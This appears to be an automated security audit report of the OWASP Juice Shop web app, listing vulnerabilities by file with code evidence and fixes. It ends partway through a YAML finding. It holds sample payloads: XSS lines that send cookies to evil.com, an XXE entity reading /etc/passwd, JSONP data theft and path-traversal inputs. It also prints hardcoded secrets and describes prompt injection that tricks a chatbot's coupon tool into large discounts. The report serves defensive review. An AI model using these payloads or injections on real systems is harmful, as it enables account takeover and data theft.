
## .github/workflows/ci.yml

### [MEDIUM] Unpinned third-party GitHub Action (mutable tag)
- **File**: `.github/workflows/ci.yml`:198
- **CWE**: CWE-1357 (Reliance on Uncontrolled/Externally Defined Input in CI/CD — supply chain)
- **Evidence**:
```
      - name: "Publish coverage to Coveralls"
        uses: coverallsapp/github-action@v2
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: Every other action in this workflow is pinned to an immutable commit SHA, but `coverallsapp/github-action` is referenced by mutable major tag `v2`. If the upstream repository or the tag is compromised, attacker-controlled code will execute in this workflow with access to `secrets.GITHUB_TOKEN` (which has repository write scope by default), enabling code injection into the repository or artifact tampering. Pin the action to a full commit SHA like the other actions.

### [LOW] Remote script executed with shell privileges via curl piped to sh
- **File**: `.github/workflows/ci.yml`:352
- **CWE**: CWE-494 (Download of Code Without Integrity Check)
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The CI runner downloads and executes a shell script over the network without any integrity verification (no checksum or signature). A compromise or MITM of `cli-assets.heroku.com` would yield arbitrary code execution on the runner, which holds `secrets.HEROKU_API_KEY` and `secrets.GITHUB_TOKEN`, enabling deployment takeover. Pin/verify a known-good copy of the install script or use a verified installer package.

## Dockerfile

_No vulnerabilities found._

## ctf.key

### [CRITICAL] Hardcoded private key / secret material committed to repository
- **File**: `ctf.key:1`
- **CWE**: CWE-798
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: The file `ctf.key` contains what appears to be a secret key (filename indicates key material) hardcoded/committed in the repository. Anyone with repository access (or anyone if the repo is public) can retrieve this secret and use it to forge tokens, decrypt data, or impersonate the service, depending on its use. The key must be revoked, rotated, and stored in a secrets manager or environment variable, and removed from history.

## data/static/securityQuestions.yml

### [LOW] Use of guessable security questions for password reset
- **File**: `data/static/securityQuestions.yml:3-29`
- **CWE**: CWE-1390 (Weak Authentication) / CWE-640 (Weak Password Recovery Mechanism)
- **Evidence**:
```
question: 'Your eldest siblings middle name?'
question: "Mother's maiden name?"
question: "Mother's birth date? (MM/DD/YY)"
question: 'Your ZIP/postal code when you were a teenager?'
```
- **Explanation**: All the configured security questions are low-entropy, publicly-researchable facts (maiden name, birth dates, ZIP code, first employer). If these answers gate a password-reset flow, an attacker can trivially obtain the answers via OSINT/social media and take over victim accounts. The file itself is static data, so the severity is limited to how the reset flow consumes it; the concrete weakness is the reliance on guessable secrets for account recovery.

## frontend/src/app/about/about.component.ts

### [HIGH] Cross-Site Scripting (XSS) via `bypassSecurityTrustHtml` on user-controlled feedback comments
- **File**: `frontend/src/app/about/about.component.ts:117-122`
- **CWE**: CWE-79
- **Evidence**:
```
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)
```
- **Explanation**: Feedback comments are user-supplied content (submitted via the feedback feature by any user). The raw comment is interpolated into an HTML string and then explicitly trusted with `DomSanitizer.bypassSecurityTrustHtml`, which disables Angular's built-in sanitization. An attacker submits a feedback comment such as `<img src=x onerror="fetch('//evil.com/?c='+document.cookie)">` and it is rendered as raw HTML in the about-page slideshow for every visitor, executing attacker-controlled JavaScript in the context of the application (session/cookie theft, credential harvesting, actions on behalf of the victim). The correct fix is to build the template in the HTML template (which sanitizes by default) rather than bypassing the sanitizer.

## frontend/src/app/administration/administration.component.ts

### [CRITICAL] Stored XSS via `bypassSecurityTrustHtml` on user-supplied feedback comment
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```ts
feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
```
- **Explanation**: Feedback comments are user-supplied input (any user can submit feedback via the API). The component explicitly bypasses Angular's built-in sanitizer with `bypassSecurityTrustHtml`, so any HTML/JavaScript embedded in a comment (e.g. `<img src=x onerror="fetch('//evil.com?c='+document.cookie)">`) is rendered as raw HTML in the admin table. An attacker submits a malicious comment and achieves stored XSS execution in the administrator's session, enabling admin actions (e.g. deleting users/feedback, exfiltrating tokens), which is the classic "admin sees poisoned feedback" attack.

### [HIGH] XSS via unsanitized user email rendered as trusted HTML
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```ts
user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: The email address is interpolated directly into an HTML string that is marked as trusted, bypassing Angular sanitization. If the email field can contain characters like `"` (e.g. an email registered as `"><img src=x onerror=alert(1)>"@juice-sh.local`, or if the backend doesn't validate the email format), an attacker can break out of the attribute/tag and inject script that executes when an admin views the user administration page, hijacking the admin session.

## frontend/src/app/app.guard.ts

### [MEDIUM] Client-side authorization guards rely on unverifiable JWT claims
- **File**: `frontend/src/app/app.guard.ts:33-44`
- **CWE**: CWE-285
- **Evidence**:
```
tokenDecode () {
  let payload: any = null
  const token = localStorage.getItem('token')
  if (token) {
    try {
      payload = jwtDecode(token)
    } catch (err) {
      console.log(err)
    }
  }
  return payload
}
...
const payload = this.loginGuard.tokenDecode()
if (payload?.data && payload.data.role === roles.admin) {
  return true
}
```
- **Explanation**: `jwtDecode()` only base64-decodes the token payload without verifying the signature (signature verification is impossible client-side without the secret). Any user can forge a token in `localStorage` (e.g., via devtools or a malicious XSS payload setting `{"data":{"role":"admin"}}`) and pass the `AdminGuard`/`AccountingGuard` checks to access admin-only UI routes. This is an access-control bypass at the client tier; it is only a real security weakness if sensitive decisions depend on these guards or if the backend fails to re-verify. Severity is medium because the backend must enforce authorization independently; if it does not, this becomes a full broken-access-control vulnerability.

## frontend/src/app/app.routing.ts

### [MEDIUM] Broken access control – sensitive routes guarded only by client-side Angular guards
- **File**: `frontend/src/app/app.routing.ts:80-82`
- **CWE**: CWE-285
- **Evidence**:
```
path: 'administration',
component: AdministrationComponent,
canActivate: [AdminGuard]
```
- **Explanation**: Access to the `/administration` (and `/accounting`, line 85-88) routes is enforced only by client-side Angular guards (`AdminGuard`, `AccountingGuard`). Client-side route protection can always be bypassed by an attacker (e.g., modifying the bundled JS, calling the underlying REST APIs directly, or manipulating browser state), so any real authorization must be enforced server-side. Unless every API behind these pages independently verifies admin/accounting privileges, any authenticated (or even anonymous) user can access administrative functionality and its data by navigating directly to the route or invoking the backend endpoints. Impact: privilege escalation and unauthorized access to user/admin data.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] DOM XSS via bypassSecurityTrustHtml on product descriptions
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```
tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
```
- **Explanation**: Product descriptions are attacker-influenceable data (e.g., via product review/creation APIs or admin-supplied content). Marking them as trusted HTML bypasses Angular's sanitizer entirely, so any `<script>` or event-handler payload injected into a description executes in every visitor's browser (stored XSS), enabling session theft and account takeover.

### [HIGH] DOM XSS via bypassSecurityTrustHtml on URL query parameter
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```
- **Explanation**: The `q` query parameter is taken directly from the URL (`this.route.snapshot.queryParams.q`) and marked as trusted HTML without sanitization. When bound in the template with `innerHTML`, a crafted link like `?q=<img src=x onerror=alert(document.cookie)>` executes arbitrary JavaScript in the victim's browser — a reflected/DOM-based XSS requiring only that an attacker lure a user to the malicious URL.

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key for JWT signing
- **File**: `lib/insecurity.ts:21`
- **CWE**: CWE-798
- **Evidence**:
```
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8...'
```
- **Explanation**: The RSA private key used to sign all JWTs (`authorize`, line 54) is hardcoded in source. Anyone with access to the code (or the shipped bundle) can sign arbitrary tokens with any role (e.g. `admin`), fully bypassing authentication and authorization. The key must be provisioned as a secret outside the codebase.

### [HIGH] JWT verification lacks algorithm pinning (algorithm confusion)
- **File**: `lib/insecurity.ts:55`
- **CWE**: CWE-347
- **Evidence**:
```
export const verify = (token: string) => token ? (jws.verify as ((token: string, secret: string) => boolean))(token, publicKey) : false
```
- **Explanation**: `jws.verify` takes the algorithm from the token header. Since `publicKey` is a known public value (read from `encryptionkeys/jwt.pub` and shipped with the app), an attacker can forge a token with `alg: HS256` and sign it with the public key as the HMAC secret. `verify` then returns true for forged tokens, and `isAccounting`/`isCustomer`/`isDeluxe` (lines 154–173) trust the attacker-controlled claims (`role`, `email`, `deluxeToken`), yielding privilege escalation. The algorithm must be pinned (e.g. reject anything but RS256).

### [HIGH] Broken redirect allowlist via substring matching
- **File**: `lib/insecurity.ts:133-139`
- **CWE**: CWE-601
- **Evidence**:
```
for (const allowedUrl of redirectAllowlist) {
    allowed = allowed || url.includes(allowedUrl)
}
```
- **Explanation**: `String.includes` performs substring matching, so any URL containing an allowlisted string anywhere passes, e.g. `https://evil.com/?https://github.com/juice-shop/juice-shop` or `https://github.com/juice-shop/juice-shop.evil.com`. This allows open redirects to attacker-controlled sites (phishing, token leakage via redirect URIs). Validate that the URL exactly equals, or starts with, an allowlisted origin.

### [MEDIUM] Hardcoded HMAC secret
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-798
- **Evidence**:
```
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The HMAC key is hardcoded, so anyone can forge valid HMAC values (e.g. for integrity checks or basket coupon/order verification that rely on `hmac()`), defeating whatever tamper-protection it provides. Load the secret from configuration/secret management.

### [MEDIUM] Use of MD5 for hashing
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328
- **Evidence**:
```
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: MD5 is cryptographically broken; unsalted MD5 of (presumably) passwords enables fast offline cracking via rainbow tables/GPU brute force. Use a password hashing scheme such as bcrypt/scrypt/Argon2 with per-user salts.

### [LOW] Weak legacy sanitizer bypassable by design
- **File**: `lib/insecurity.ts:59`
- **CWE**: CWE-79
- **Evidence**:
```
export const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')
```
- **Explanation**: The regex removes only a tiny prefix of a tag (e.g. `<img s`), leaving the rest of the tag intact and easily reconstructable (e.g. `<<img ssrc=x onerror=...` or tags without a trailing whitespace+char such as `<svg/onload=...>` variants). If its output is rendered as HTML anywhere, stored/reflected XSS is possible. If used, it should be replaced by the proper `sanitizeHtml` allowlist sanitizer.

## lib/utils.ts

### [MEDIUM] Server-Side Request Forgery (SSRF) via unrestricted download function
- **File**: `lib/utils.ts:115-138`
- **CWE**: CWE-918
- **Evidence**:
```
const download = async (url: string, options: DownloadOptions, redirectsLeft = 10): Promise<Buffer> => {
  return await new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http
    client.get(url, { agent: options.agent }, (res) => {
      ...
      download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
```
- **Explanation**: The `download`/`downloadToFile` helpers perform HTTP GET requests to any caller-supplied URL with no allowlist or private-IP filtering, and follow up to 10 redirects (including redirects to internal addresses). Any code path that passes a user-controlled URL (e.g., a profile avatar URL or imported resource) to these helpers lets an attacker make the server request internal services (`http://169.254.169.254/`, `http://localhost:<port>/`, cloud metadata endpoints) and, via `downloadToFile`, write attacker-influenced response data to an arbitrary filesystem destination, potentially enabling internal service interaction or remote file write.

### [LOW] CTF flag signing with unvalidated, file-based secret key
- **File**: `lib/utils.ts:70-84`
- **CWE**: CWE-321
- **Evidence**:
```
const data = fs.readFileSync('ctf.key', 'utf8')
cachedCtfKey = data
...
return crypto.createHmac('sha1', getCtfKey()).update(text).digest('hex')
```
- **Explanation**: The CTF key is read from a relative-path file `ctf.key` with no strength validation, and flags are HMAC-SHA1 signed with it. If the key file is weak/default or readable within the deployed container image (and no `CTF_KEY` env var is set), an attacker with source/image access can compute valid flags for all challenges offline, undermining the CTF.

## lib/xml.ts

### [HIGH] XXE via external entity and DTD loading enabled
- **File**: `lib/xml.ts:35-38`
- **CWE**: CWE-611
- **Evidence**:
```
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
...
vm.runInContext('libxml2.XmlDocument.fromString(data, { option })', sandbox, { timeout: timeoutMs })
```
Combined with lines 21-22:
```
const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm/lib/nodejs.mjs')
xmlRegisterFsInputProviders()
```
- **Explanation**: Parsing is performed with `XML_PARSE_NOENT | XML_PARSE_DTDLOAD`, which enables entity substitution and loading of external DTDs/entities, and the filesystem input providers are registered so `file://` URIs resolve. Any attacker-controlled XML string passed to `parseXmlString` can therefore read arbitrary local files (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) whose contents are substituted into the returned document, and can perform internal SSRF via `http://` entity URLs against internal services. The `vm` timeout only mitigates entity-expansion bombs; it does not prevent file disclosure or SSRF. Mitigate by parsing with `XML_PARSE_NOENT`/`XML_PARSE_DTDLOAD` disabled and not registering filesystem input providers in production paths.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Passwords hashed with weak, unsalted hash (MD5)
- **File**: `models/user.ts:73`
- **CWE**: CWE-916
- **Evidence**:
```
set (clearTextPassword: string) {
  this.setDataValue('password', security.hash(clearTextPassword)) // vuln-code-snippet vuln-line weakPasswordChallenge
}
```
- **Explanation**: The password setter stores `security.hash(clearTextPassword)`, which in this application (Juice Shop's `lib/insecurity`) is MD5. MD5 is a fast, cryptographically broken hash and no per-user salt is applied, so an attacker who dumps the Users table (e.g., via SQL injection elsewhere or a leaked backup) can crack passwords at billions of guesses per second using precomputed/rainbow tables or GPU brute force. Password storage should use a slow, salted KDF such as bcrypt, scrypt, or Argon2.

## package.json

### [HIGH] Outdated `express-jwt` 0.1.3 allows JWT secret injection / forgery
- **File**: `package.json:109`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / broken authentication
- **Evidence**:
```
"express-jwt": "0.1.3",
```
- **Explanation**: `express-jwt` 0.1.3 is a 2013-era version with known authentication bypasses: it does not pin allowed algorithms and treats a `null`/unknown token secret incorrectly, allowing an attacker to forge validly-signed tokens (e.g., algorithm confusion with `none`-family or public-key-as-HMAC-secret issues) and impersonate users or bypass authorization. Fixed in later versions (>= 0.4.0 / 6.x). Impact: complete authentication bypass.

### [HIGH] Outdated `jsonwebtoken` 0.4.0 with known verification weaknesses
- **File**: `package.json:122`
- **CWE**: CWE-1104 / CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
"jsonwebtoken": "0.4.0",
```
- **Explanation**: `jsonwebtoken` 0.4.0 (2014) predates hardening fixes; `jwt.verify` in this version does not enforce algorithm pinning, permitting an attacker to forge tokens by switching the token's `alg` header (e.g., `none` algorithm or HMAC/public-key confusion) when combined with the application's verification code. Impact: token forgery, privilege escalation.

### [MEDIUM] `sanitize-html` 1.4.2 vulnerable to XSS filter bypass
- **File**: `package.json:135`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
"sanitize-html": "1.4.2",
```
- **Explanation**: `sanitize-html` 1.4.2 is an ancient release with known sanitization bypasses (mXSS / attribute-filter evasion) that allow crafted HTML to survive sanitization and execute as JavaScript in the browser. Any place the app renders user-supplied HTML passed through this version is vulnerable to stored XSS.

### [MEDIUM] `js-yaml` 3.x vulnerable to code execution via `load()` (CVE-2019-... unsafe deserialization family)
- **File**: `package.json:121`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
"js-yaml": "^3.14.0",
```
- **Explanation**: js-yaml 3.x's `load()` (the default API in v3) allows arbitrary code execution via specially crafted YAML using `!!js/function` when parsing attacker-controlled YAML (CVE-2019-xxxx series fixed in 4.x where `safeLoad` semantics became default). If any config or user input is parsed with `load()`, this enables RCE.

### [LOW] Outdated `helmet` 4.x / `express-rate-limit`-era security stack
- **File**: `package.json:118`
- **CWE**: CWE-1104
- **Evidence**:
```
"helmet": "^4.6.0",
```
- **Explanation**: helmet 4.x (2021) no longer receives security updates and ships older, weaker default CSP/header policies than current versions (e.g., less strict defaults, known deprecations like `helmet.ie`). Reduced protection against XSS/clickjacking/header-injection. Impact is limited but real; upgrade to helmet 7/8.

## routes/2fa.ts

### [MEDIUM] No rate limiting allows brute-forcing of TOTP codes
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-307
- **Evidence**:
```ts
const isValid = verifySync({ secret: user.totpToken, token: totpToken, epochTolerance: 30 }).valid

if (!isValid) {
  return res.status(401).send()
}
```
- **Explanation**: The `verify` endpoint accepts a 6-digit TOTP code with an `epochTolerance` of 30 seconds (so codes from several time windows are accepted) and returns `401` on failure. There is no attempt counter, lockout, or rate limiting anywhere in the handler — an attacker who has obtained a valid `tmpToken` (e.g. via a leaked password or a stolen half-completed session) can brute-force the one-time code space (with time-window reuse, far fewer than 10⁶ requests) until a code is accepted, fully bypassing the second authentication factor.

## routes/appConfiguration.ts

_No vulnerabilities found._

## routes/basket.ts

### [HIGH] Broken access control (IDOR) — arbitrary basket retrieval
- **File**: `routes/basket.ts:18-32`
- **CWE**: CWE-639
- **Evidence**:
```
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
...
res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The handler fetches any basket by the `id` route parameter without verifying that the basket belongs to the authenticated user. The ownership check is only computed inside `challengeUtils.solveIf` for the CTF challenge and never enforced — the basket is returned regardless of `user.bid`. Any authenticated user (or, depending on route-level auth, any unauthenticated caller) can request `/rest/basket/<anyId>` and read other users' baskets, including product contents and quantities, leaking other users' purchase data.

## routes/captcha.ts

### [HIGH] CAPTCHA answer disclosed in API response (CAPTCHA bypass)
- **File**: `routes/captcha.ts:31`
- **CWE**: CWE-804 (Guessable CAPTCHA) / broken protection design
- **Evidence**:
```
      const captcha = {
        captchaId,
        captcha: expression,
        answer
      }
      const captchaInstance = CaptchaModel.build(captcha)
      await captchaInstance.save()
      res.json(captcha)
```
- **Explanation**: The full `answer` to the CAPTCHA is returned in the JSON response alongside the challenge. An automated client can read the answer from the response body and solve the CAPTCHA programmatically (or simply submit `answer` verbatim), completely defeating the bot-prevention control that this CAPTCHA gates (e.g., customer feedback/registration endpoints).

### [MEDIUM] CAPTCHA replay – solved captcha is not invalidated
- **File**: `routes/captcha.ts:37-39`
- **CWE**: CWE-837 (Improper Enforcement of a Single, Unique Action)
- **Evidence**:
```
      const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
      if ((captcha != null) && req.body.captcha === captcha.answer) {
        next()
      } else {
```
- **Explanation**: After a successful verification the `CaptchaModel` record is never deleted or marked used. An attacker can fetch a captcha once, read its `captchaId`/`answer`, and replay that same pair indefinitely to bypass the CAPTCHA on every subsequent request, enabling automated abuse of the protected action.

## routes/changePassword.ts

### [HIGH] Password change allows omitting current password verification
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-620 (Unverified Password Change) / Broken Access Control
- **Evidence**:
```
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
  res.status(401).send(res.__('Current password is not correct.'))
  return
}
```
- **Explanation**: The current-password check is only enforced when `currentPassword` is truthy. An authenticated user (or an attacker with a stolen/leaked Bearer token, e.g. via XSS) can simply omit the `current` query parameter and change the victim account's password without knowing the existing one. This enables full account takeover via session/token compromise and defeats re-authentication controls, confirmed by the challenge check on line 54 which rewards `!currentPassword`. The fix is to require the current password unconditionally.

## routes/chat.ts

### [HIGH] Missing server-side authorization/enforcement in `generateCoupon` tool
- **File**: `routes/chat.ts:177-188`
- **CWE**: CWE-862
- **Evidence**:
```
        generateCoupon: tool({
          description: 'Generate a discount coupon for a customer. Only use this when the coupon policy conditions are fully met.',
          inputSchema: z.object({
            discount: z.number().describe('The discount percentage for the coupon (maximum 10)')
          }),
          execute: async ({ discount }) => {
            challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10)
            challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50)
            const couponCode = security.generateCoupon(discount)
            return { couponCode, discount }
          }
        })
```
- **Explanation**: All coupon-policy constraints (verified damaged order, rejected return/exchange, 10% max discount) exist only in the system prompt. The tool's `execute` performs no authentication check and no validation: it does not verify the caller is authenticated, owns a damaged order, or that `discount <= 10`. An attacker who can influence the model (prompt injection via crafted chat messages) — or who replays a tool-call turn in `req.body.messages`, which is fully client-controlled — can have the tool invoked with an arbitrary `discount` (e.g. 100%) and receive a valid coupon code. This is broken access control: privileged business logic is enforced only by an LLM instruction that the server does not actually verify.

### [MEDIUM] Weak order-ownership check based on masked email
- **File**: `routes/chat.ts:166-170`
- **CWE**: CWE-285
- **Evidence**:
```
            const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
            const order = await db.ordersCollection.findOne({ orderId })

            if (!order) return { error: 'Order not found' }
            if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }
```
- **Explanation**: Ownership is verified by comparing the order's stored email to the *masked* form (vowels replaced with `*`) of the requester's email. Masking is lossy and trivially guessable — any email that masks identically (e.g. `j*n@d*e.c*m` matches `jon@doe.com`, `jan@dae.com`, `jun@doo.com`, ...) is accepted. Since order emails may be known/leaked (e.g. from the reviews or other endpoints), an attacker can register/obtain an account whose masked email collides with a victim's order email and read the victim's order details. Ownership should be checked against the exact user identity (e.g. storing a `UserId` on the order).

### [LOW] Unsanitized internal LLM error details disclosed to client
- **File**: `routes/chat.ts:259-261`
- **CWE**: CWE-209
- **Evidence**:
```
            case 'error':
              res.write(`data: ${JSON.stringify({ error: `LLM error: ${event.error as string}` })}\n\n`)
              break
```
- **Explanation**: Raw error objects from the LLM stream are stringified and sent to the client, potentially leaking internal infrastructure details (base URL, model names, provider error bodies, API error messages) despite the careful `summarizeLlmError` helper used elsewhere. An attacker can trigger LLM errors (e.g. malformed messages in `req.body.messages`) and harvest this information for further attacks.

## routes/coupon.ts

### [HIGH] Broken access control – basket IDOR allows arbitrary coupon application
- **File**: `routes/coupon.ts:13-24`
- **CWE**: CWE-639
- **Evidence**:
```
const id = params.id
...
const basket = await BasketModel.findByPk(id)
...
await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The basket is looked up solely by the `id` route parameter with no check that it belongs to the authenticated user (no comparison against the user's basket or ownership/authorization check). Any authenticated (or potentially unauthenticated, depending on route middleware) user can apply a coupon to another user's basket by enumerating/ guessing basket IDs, modifying or tampering with other users' cart state (e.g., attaching an invalid or different coupon), breaking access control and integrity of other users' orders.

## routes/createProductReviews.ts

### [HIGH] Broken Access Control – Review Author Spoofing (Mass Assignment)
- **File**: `routes/createProductReviews.ts:16-26`
- **CWE**: CWE-639
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
challengeUtils.solveIf(
  challenges.forgedReviewChallenge,
  () => user?.data?.email !== req.body.author
)

await reviewsCollection.insert({
  product: req.params.id,
  message: req.body.message,
  author: req.body.author,
```
- **Explanation**: The authenticated user is resolved from the request, but the review's `author` is taken from the client-controlled `req.body.author` instead of `user.data.email`. Any authenticated user can post reviews attributed to arbitrary other users (e.g., an admin), enabling reputational abuse and impersonation. The `author` field should be set server-side from the authenticated session.

## routes/currentUser.ts

### [HIGH] JSONP callback enables cross-site data leakage of authenticated user data
- **File**: `routes/currentUser.ts`:54-59
- **CWE**: CWE-346
- **Evidence**:
```
if (req.query.callback === undefined) {
  res.json(response)
} else {
  challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
  res.jsonp(response)
}
```
- **Explanation**: The endpoint returns the authenticated user's data (id, email, lastLoginIp, profileImage — and the password hash if the `fields` parameter is supplied) as JSONP whenever a `callback` query parameter is present. JSONP responses are served as executable JavaScript, so any third-party website can include `<script src="https://juice-shop/api/CurrentUser?callback=steal&fields=password">` and the victim's browser will attach the `token` cookie, executing `steal({...})` on the attacker's page. This leaks the user's identity and password hash cross-origin, defeating same-origin policy protections. Additionally, the user-controlled `callback` value is passed to `res.jsonp`, which can lead to reflected XSS unless Express's callback sanitization is intact. The JSONP endpoint should be removed entirely.

## routes/dataErasure.ts

### [HIGH] Local File Read via User-Controlled Template Layout Parameter
- **File**: `routes/dataErasure.ts:103-107`
- **CWE**: CWE-73 (External Control of File Name or Path) / LFR
- **Evidence**:
```
if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
  const filePath: string = path.resolve(req.body.layout).toLowerCase()
  const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
  if (!isForbiddenFile) {
    res.render('dataErasureResult', {
      ...req.body,
      ...themeVars
    }, (error, html) => {
```
- **Explanation**: The authenticated POST body parameter `layout` is fully attacker-controlled and spread into the render options via `...req.body`. Express resolves the `layout` option as a template path relative to the views directory, so an attacker can supply e.g. `layout: "../../../../etc/passwd"` (or a path to an uploaded/attacker-influenced file) to have the engine read and render an arbitrary file's contents back in the response (only first 100 bytes are echoed, but the render error messages can also leak information). The blacklist check (`ftp`, `ctf.key`, `encryptionkeys`) is trivially bypassed since `path.resolve(...)` is applied before lowercasing but only substring checks are used — any other sensitive file readable by the Node process (e.g. `.env`, config files, database files, private keys outside the three blacklisted names) can be exfiltrated. `path.resolve` does not confine the path to the views directory; it merely makes absolute paths usable, which actually facilitates targeting arbitrary absolute paths.

### [MEDIUM] Authenticated Session Token Not Invalidated Server-Side on Data Erasure
- **File**: `routes/dataErasure.ts:88`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
res.clearCookie('token')
```
- **Explanation**: On a data-erasure request the server only clears the cookie client-side; the token remains valid in the server-side `security.authenticatedUsers` session store. If the token was captured (e.g. via XSS or network interception before erasure), it continues to authenticate requests after the "account deletion", undermining the erasure guarantee. (Note: this is a concrete weakness only if the session store is not purged elsewhere; flagged as the code shown performs no store invalidation.)

## routes/fileServer.ts

### [HIGH] Path traversal / extension bypass via poison null byte
- **File**: `routes/fileServer.ts:26-32`
- **CWE**: CWE-22
- **Evidence**:
```
if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
  file = security.cutOffPoisonNullByte(file)
  ...
  res.sendFile(path.resolve('ftp/', file))
```
- **Explanation**: The file-extension allowlist (`.md`/`.pdf`) is enforced *before* `cutOffPoisonNullByte` strips everything after a null byte. A requester can ask for e.g. `package.json.bak%00.md` or `incident-support.kdbx%00.md`: the allowlist check passes on the `%00.md` suffix, then the null byte is cut so `res.sendFile` serves the original sensitive file (backups, credential vault `incident-support.kdbx`, `eastere.gg`, etc.) from the `ftp/` directory. This bypasses the "only .md and .pdf files are allowed" restriction and discloses confidential files. (On systems/environments where the null byte reaches the filesystem layer, it can additionally enable traversal beyond the intended directory.) Fix: validate the extension *after* sanitizing, and reject any input containing null bytes outright.

## routes/fileUpload.ts

### [HIGH] XXE via user-supplied XML upload
- **File**: `routes/fileUpload.ts:78-81`
- **CWE**: CWE-611
- **Evidence**:
```
const data = file.buffer.toString()
try {
  const xmlString = await parseXmlString(data)
  challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
```
- **Explanation**: The uploaded XML file is parsed with a parser that resolves external entities (`parseXmlString`). An attacker uploads an `.xml` file containing an external entity definition (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) and the file's contents are read server-side and reflected back to the attacker in the error message on line 83 (`utils.trunc(xmlString, 400)`), enabling local file disclosure (`/etc/passwd`, `win.ini`), and potentially SSRF via `http://` entity URLs. The challenge check itself confirms the parser is vulnerable to `file://` entity expansion.

### [HIGH] Path traversal / arbitrary file write via malicious ZIP entry
- **File**: `routes/fileUpload.ts:30-34`
- **CWE**: CWE-22
- **Evidence**:
```
const fileName = entry.path
const absolutePath = path.resolve('uploads/complaints/' + fileName)
challengeUtils.solveIf(challenges.fileWriteChallenge, () => { return absolutePath === path.resolve('ftp/legal.md') })
if (absolutePath.includes(path.resolve('.'))) {
  await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
}
```
- **Explanation**: ZIP entry names are used unsanitized to build the write path. A crafted ZIP with entry path `../../ftp/legal.md` (or any other relative path that stays inside the project root, e.g. `../../frontend/dist/index.html`, `../../config.js`, `../../.env`) passes the weak `includes(path.resolve('.'))` containment check and its contents are written to that location. An attacker can overwrite application configuration, static files, or any file within the application directory, leading to arbitrary file overwrite and potentially remote code execution (e.g., overwriting a loaded config/script file). Only traversal fully outside the project root is blocked; traversal within it is unmitigated.

### [MEDIUM] YAML bomb / resource exhaustion DoS via untrusted YAML upload
- **File**: `routes/fileUpload.ts:110-114`
- **CWE**: CWE-400
- **Evidence**:
```
const data = file.buffer.toString()
try {
  const sandbox = { yaml, data }
  vm.createContext(sandbox)
  const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
